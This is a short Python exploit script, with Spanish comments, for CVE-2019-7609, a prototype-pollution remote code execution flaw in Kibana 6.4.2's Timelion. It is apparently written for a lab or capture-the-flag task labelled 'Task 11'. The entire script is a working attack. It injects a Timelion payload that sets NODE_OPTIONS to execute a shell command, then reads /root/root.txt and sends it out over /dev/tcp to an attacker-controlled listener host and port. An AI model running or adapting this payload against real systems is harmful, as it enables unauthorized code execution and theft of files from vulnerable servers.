"""Explotación CVE-2019-7609 Kibana 6.4.2 Timelion prototype pollution RCE (Task 11)."""
import sys, requests, json

TARGET = sys.argv[1] if len(sys.argv) > 1 else 'http://10.80.173.184:5601'
LHOST = sys.argv[2] if len(sys.argv) > 2 else '192.168.130.56'
LPORT = sys.argv[3] if len(sys.argv) > 3 else '8080'

# Comando: leer /root/root.txt y enviarlo al listener TCP vía /dev/tcp (bash)
cmd = f"bash -c 'cat /root/root.txt > /dev/tcp/{LHOST}/{LPORT}'"

# Payload Timelion exacto del CVE-2019-7609 (prototype pollution)
# json.dumps se encarga de escapar todo para el cuerpo JSON.
timelion = ('.es(*).props(label.__proto__.env.AAAA=\'require("child_process").exec("'
            + cmd + '");process.exit()//\')'
            '.props(label.__proto__.env.NODE_OPTIONS=\'--require /proc/self/environ\')')

body = {"sheets": [timelion]}

print('[*] Objetivo:', TARGET)
print('[*] LHOST:', LHOST, 'LPORT:', LPORT)
print('[*] Comando:', cmd)
print('[*] Payload Timelion:', timelion[:200], '...')

try:
    r = requests.post(TARGET + '/api/timelion/run', json=body, timeout=20,
                      headers={'User-Agent': 'Mozilla/5.0', 'kbn-xsrf': 'true'})
    print(f'[*] HTTP {r.status_code} | {r.text[:500]}')
except Exception as e:
    print('[!] Error:', e)
